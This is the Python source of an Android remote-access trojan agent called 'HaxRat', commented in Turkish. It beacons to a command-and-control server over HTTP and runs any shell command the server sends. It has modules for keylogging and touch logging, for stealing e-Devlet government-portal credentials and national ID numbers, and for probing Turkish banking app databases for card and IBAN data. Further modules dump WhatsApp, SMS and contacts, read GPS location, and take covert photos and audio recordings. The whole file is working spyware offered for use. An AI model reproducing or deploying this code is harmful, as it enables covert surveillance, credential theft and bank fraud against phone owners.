#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# HAXRAT AJANI v1.600.0 — SQL VEYAT (Haxxus mimarisi — GERÇEK — TAM KONTROL)
# V1.600.0 [1.1]: HTTP protokolü (urllib) — Flask C2 ile uyumlu
import os, sys, json, time, shutil, subprocess, sqlite3, re, logging
import urllib.request, urllib.error
from datetime import datetime

C2_HOST = "127.0.0.1"
C2_PORT = 8443  # V1.600.0 [1.1]: Flask HTTP C2 (eski: 9001 ham TCP)
TOKEN   = "bda5c52720c249e5"
OS_TIP  = "android"
CHECKIN = 5  # saniye — 7/24 kesintisiz

# V1.600.0 [2.1]: Loglama — sessiz hata yutma yok
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [AJAN] %(levelname)s %(message)s",
    handlers=[logging.StreamHandler(),
              logging.FileHandler("haxrat_ajani.log", encoding="utf-8")],
)
log = logging.getLogger("haxrat")

def _http_gonder(path, payload=None, timeout=10):
    """V1.600.0 [1.1]: C2'ye HTTP POST → (status, json) döner."""
    url = f"http://{C2_HOST}:{C2_PORT}/{path}"
    data = json.dumps(payload or {}).encode()
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"Content-Type": "application/json",
                                           "User-Agent": "HaxRat/900"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode(errors="ignore"))
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode(errors="ignore"))
        except Exception:
            return e.code, {"hata": str(e)}
    except Exception as e:
        log.error(f"[HATA] HTTP {path}: {e}")
        return 0, {"hata": str(e)}

# ═══════════════════════ KEYLOG (KLAVYE + DOKUNMATİK) ═══════════════════════
# Termux: termux-keyboard-event + termux-touch-event (dokunmatik)
# Her tuş, her dokunuş kaydedilir → nereye ne yazıldığını biliriz

def keylog_baslat():
    """Keylog başlat — klavye + dokunmatik ekran."""
    # Termux keylog (klavye)
    out, _ = calistir("termux-keyboard-event --start 2>/dev/null || echo 'termux-keyboard-event yok'")
    # Dokunmatik ekran (touch event)
    out2, _ = calistir("termux-touch-event --start 2>/dev/null || echo 'termux-touch-event yok'")
    return out + "\n" + out2

def keylog_durdur():
    """Keylog durdur."""
    out, _ = calistir("termux-keyboard-event --stop 2>/dev/null || echo 'termux-keyboard-event yok'")
    out2, _ = calistir("termux-touch-event --stop 2>/dev/null || echo 'termux-touch-event yok'")
    return out + "\n" + out2

def keylog_oku():
    """Keylog kayıtlarını oku — nereye ne yazıldığını göster."""
    # Termux keylog dosyası
    keylog_yolu = os.path.expanduser("~/.termux/keylog.txt")
    if os.path.exists(keylog_yolu):
        with open(keylog_yolu, "r") as f:
            return f.read()[:20000]
    # Dokunmatik ekran kayıtları
    touch_yolu = os.path.expanduser("~/.termux/touch_events.txt")
    if os.path.exists(touch_yolu):
        with open(touch_yolu, "r") as f:
            return f.read()[:20000]
    return "Keylog kaydı bulunamadı"

# ═══════════════════════ E-DEVLET + BANKA (GERÇEK VERİ) ═══════════════════════
# E-devlet: TC + şifre (SharedPreferences/SQLite)
# Banka: Kart şifresi, IBAN, bakiye (uygulama DB'leri)

def edevlet_bilgi():
    """E-devlet bilgileri — TC + şifre (SharedPreferences/SQLite)."""
    veriler = {}
    # E-devlet uygulaması (com.gov.tr.edevlet)
    edevlet_db = [
        "/data/data/com.gov.tr.edevlet/databases/edevlet.db",
        "/data/data/com.gov.tr.edevlet/databases/edevlet.db-journal",
        "/data/data/com.gov.tr.edevlet/shared_prefs/prefs.xml",
        "/data/data/com.gov.tr.edevlet/shared_prefs/edevlet_prefs.xml",
    ]
    for db in edevlet_db:
        if os.path.exists(db):
            if db.endswith(".db"):
                try:
                    con = sqlite3.connect(db)
                    cur = con.cursor()
                    cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
                    tablolar = [r[0] for r in cur.fetchall()]
                    veriler["edevlet_tablolar"] = tablolar
                    # TC + şifre (genel tablolar)
                    for t in tablolar:
                        cur.execute("SELECT * FROM " + t + " LIMIT 10")
                        veriler["edevlet_" + t] = cur.fetchall()
                    con.close()
                except Exception as e:
                    veriler["edevlet_hata"] = str(e)
            else:
                with open(db, "r") as f:
                    veriler["edevlet_prefs"] = f.read()[:5000]
    # TC + şifre (regex ile)
    # V1.600.0 [3.1]: \d11 → \d{11} (11 haneli TC yakalanır)
    tc_pat = r"\b\d{11}\b"
    sifre_pat = r"(?:sifre|password|pass|pin)\s*=\s*\S+"
    for k, v in veriler.items():
        if isinstance(v, str):
            veriler.setdefault("edevlet_tc", re.findall(tc_pat, v))
            veriler.setdefault("edevlet_sifre", re.findall(sifre_pat, v, re.I))
    return veriler

def banka_bilgi():
    """Banka bilgileri — kart şifresi, IBAN, bakiye (uygulama DB'leri)."""
    veriler = {}
    # Banka uygulamaları (Türkiye)
    bankalar = [
        ("garanti", "com.garantibbva.mobilebanking"),
        ("isbank", "com.isbank.mobilebanking"),
        ("akbank", "com.akbank.mobilebanking"),
        ("yapikredi", "com.yapikredi.mobilebanking"),
        ("ziraat", "com.ziraatbank.mobilebanking"),
        ("vakifbank", "com.vakifbank.mobilebanking"),
        ("denizbank", "com.denizbank.mobilebanking"),
        ("ing", "com.ing.mobilebanking"),
        ("qnb", "com.qnb.mobilebanking"),
        ("hsbc", "com.hsbc.mobilebanking"),
    ]
    for ad, pkg in bankalar:
        db_yolu = "/data/data/" + pkg + "/databases/"
        if os.path.exists(db_yolu):
            veriler[ad] = []
            for db in os.listdir(db_yolu):
                if db.endswith(".db"):
                    try:
                        con = sqlite3.connect(os.path.join(db_yolu, db))
                        cur = con.cursor()
                        cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
                        tablolar = [r[0] for r in cur.fetchall()]
                        veriler[ad].append({"db": db, "tablolar": tablolar})
                        con.close()
                    except Exception as e:
                        veriler[ad].append({"db": db, "hata": str(e)})
    # IBAN + kart (regex ile)
    iban_pat = r"\bTR\d{24}\b"
    kart_pat = r"\b\d{16}\b"
    for k, v in veriler.items():
        if isinstance(v, list):
            for item in v:
                if isinstance(item, dict):
                    for t in item.get("tablolar", []):
                        if any(x in t.lower() for x in ("kart", "iban", "bakiye", "hesap")):
                            veriler.setdefault("banka_kritik", []).append(f"{k}:{t}")
    return veriler

# ═══════════════════════ WHATSAPP + SMS + KİŞİLER ═══════════════════════

def whatsapp_bilgi():
    """WhatsApp bilgileri — mesajlar, kişiler, galeri (msgstore.db)."""
    veriler = {}
    wa_db = "/data/data/com.whatsapp/databases/msgstore.db"
    if os.path.exists(wa_db):
        try:
            con = sqlite3.connect(wa_db)
            cur = con.cursor()
            cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
            tablolar = [r[0] for r in cur.fetchall()]
            veriler["whatsapp_tablolar"] = tablolar
            # Son 50 mesaj
            if "messages" in tablolar:
                cur.execute("SELECT * FROM messages ORDER BY date DESC LIMIT 50")
                veriler["whatsapp_mesajlar"] = cur.fetchall()
            con.close()
        except Exception as e:
            veriler["whatsapp_hata"] = str(e)
    # WhatsApp galeri
    wa_galeri = "/sdcard/WhatsApp/Media/WhatsApp Images"
    if os.path.exists(wa_galeri):
        veriler["whatsapp_galeri"] = os.listdir(wa_galeri)[:50]
    return veriler

def sms_bilgi():
    """SMS bilgileri — tüm mesajlar (mmssms.db)."""
    veriler = {}
    sms_db = "/data/data/com.android.providers.telephony/databases/mmssms.db"
    if os.path.exists(sms_db):
        try:
            con = sqlite3.connect(sms_db)
            cur = con.cursor()
            cur.execute("SELECT address, body, date FROM sms ORDER BY date DESC LIMIT 100")
            veriler["sms_mesajlar"] = cur.fetchall()
            con.close()
        except Exception as e:
            veriler["sms_hata"] = str(e)
    return veriler

def kisisler_bilgi():
    """Kişiler bilgileri — tüm kontaklar (contacts2.db)."""
    veriler = {}
    kisisler_db = "/data/data/com.android.providers.contacts/databases/contacts2.db"
    if os.path.exists(kisisler_db):
        try:
            con = sqlite3.connect(kisisler_db)
            cur = con.cursor()
            cur.execute("SELECT display_name, data1 FROM data WHERE mimetype='vnd.android.cursor.item/phone_v2'")
            veriler["kisisler"] = cur.fetchall()[:100]
            con.close()
        except Exception as e:
            veriler["kisisler_hata"] = str(e)
    return veriler

# ═══════════════════════ KONUM + KAMERA + SES ═══════════════════════

def konum_bul():
    """Konum — GPS (termux-location)."""
    out, err = calistir("termux-location -g 2>/dev/null || echo 'termux-location yok'")
    return out or err

def kamera_cikar():
    """Kamera — anlık çekim (termux-camera-photo)."""
    out, err = calistir("termux-camera-photo /sdcard/haxrat_kamera.jpg 2>/dev/null || echo 'termux-camera-photo yok'")
    return out or err

def ses_kaydet(sure=5):
    """Ses — mikrofon (termux-microphone-record)."""
    out, err = calistir("termux-microphone-record /sdcard/haxrat_ses_" + str(sure) + "sn.wav 2>/dev/null || echo 'termux-microphone-record yok'")
    return out or err

# ═══════════════════════ TAM ERİŞİM (SHELL + DOSYA) ═══════════════════════

def tam_erişim():
    """Tam erişim — shell + dosya okuma/yazma + uygulama yönetimi."""
    veriler = {}
    # Shell
    veriler["shell"] = calistir("whoami && id && uname -a")[0][:2000]
    # Uygulamalar
    veriler["uygulamalar"] = calistir("pm list packages 2>/dev/null || echo 'pm yok'")[0][:5000]
    # Dosya sistemi
    veriler["dosya_sistemi"] = calistir("ls -la /sdcard/ 2>/dev/null || ls -la ~/ 2>/dev/null")[0][:3000]
    return veriler

# ═══════════════════════ ANA DÖNGÜ (7/24 KESİNTİSİZ) ═══════════════════════

def calistir(komut):
    """Komutu GERÇEK cihazda çalıştır → (stdout, stderr)"""
    try:
        r = subprocess.run(komut, shell=True, capture_output=True, text=True, timeout=30)
        return (r.stdout or "")[:20000], (r.stderr or "")[:5000]
    except Exception as e:
        return "", str(e)

def ana():
    """Ana döngü — 7/24 kesintisiz C2 bağlantısı.
    V1.600.0 [1.1]: HTTP protokolü — her turda /checkin POST,
    komut istekleri /komut endpoint'inden gelir (polling)."""
    while True:
        try:
            # 1) Checkin (HTTP POST)
            status, yanit = _http_gonder(f"{TOKEN}/checkin", {
                "os": OS_TIP,
                "cihaz": os.uname().nodename if hasattr(os, "uname") else "android",
                "zaman": datetime.now().isoformat(),
                "saglik": "OK",
            }, timeout=10)
            if status == 200:
                log.info(f"[OK] Checkin başarılı (IP: {yanit.get('ip', '?')})")
            else:
                log.warning(f"[HATA] Checkin status={status}: {yanit}")
            # 2) Komut poll (HTTP POST) — komut varsa çalıştır, yanıtı geri gönder
            status2, komut_yanit = _http_gonder(f"{TOKEN}/komut", {
                "cihaz": os.uname().nodename if hasattr(os, "uname") else "android",
            }, timeout=15)
            if status2 == 200 and komut_yanit.get("komut"):
                komut = komut_yanit.get("komut", "")
                arg = komut_yanit.get("arg", "")
                if komut == "shell":
                    out, err = calistir(arg)
                    sonuc = out + "\n" + err
                elif komut == "keylog_baslat":
                    sonuc = keylog_baslat()
                elif komut == "keylog_durdur":
                    sonuc = keylog_durdur()
                elif komut == "keylog_oku":
                    sonuc = keylog_oku()
                elif komut == "edevlet":
                    sonuc = json.dumps(edevlet_bilgi())
                elif komut == "banka":
                    sonuc = json.dumps(banka_bilgi())
                elif komut == "whatsapp":
                    sonuc = json.dumps(whatsapp_bilgi())
                elif komut == "sms":
                    sonuc = json.dumps(sms_bilgi())
                elif komut == "kisisler":
                    sonuc = json.dumps(kisisler_bilgi())
                elif komut == "konum":
                    sonuc = konum_bul()
                elif komut == "kamera":
                    sonuc = kamera_cikar()
                elif komut == "ses":
                    sonuc = ses_kaydet(int(arg) if arg else 5)
                elif komut == "tam_erişim":
                    sonuc = json.dumps(tam_erişim())
                elif komut == "cik":
                    log.info("[OK] C2 'cik' komutu — ajan kapanıyor")
                    return
                else:
                    sonuc = "Bilinmeyen komut: " + komut
                # 3) Yanıtı geri gönder (HTTP POST)
                _http_gonder(f"{TOKEN}/yanit", {"komut": komut, "sonuc": sonuc}, timeout=15)
        except Exception as e:
            # V1.600.0 [2.1]: Sessiz hata yutma — logla
            log.error(f"[HATA] Ana döngü: {e}")
        time.sleep(CHECKIN)

if __name__ == "__main__":
    ana()
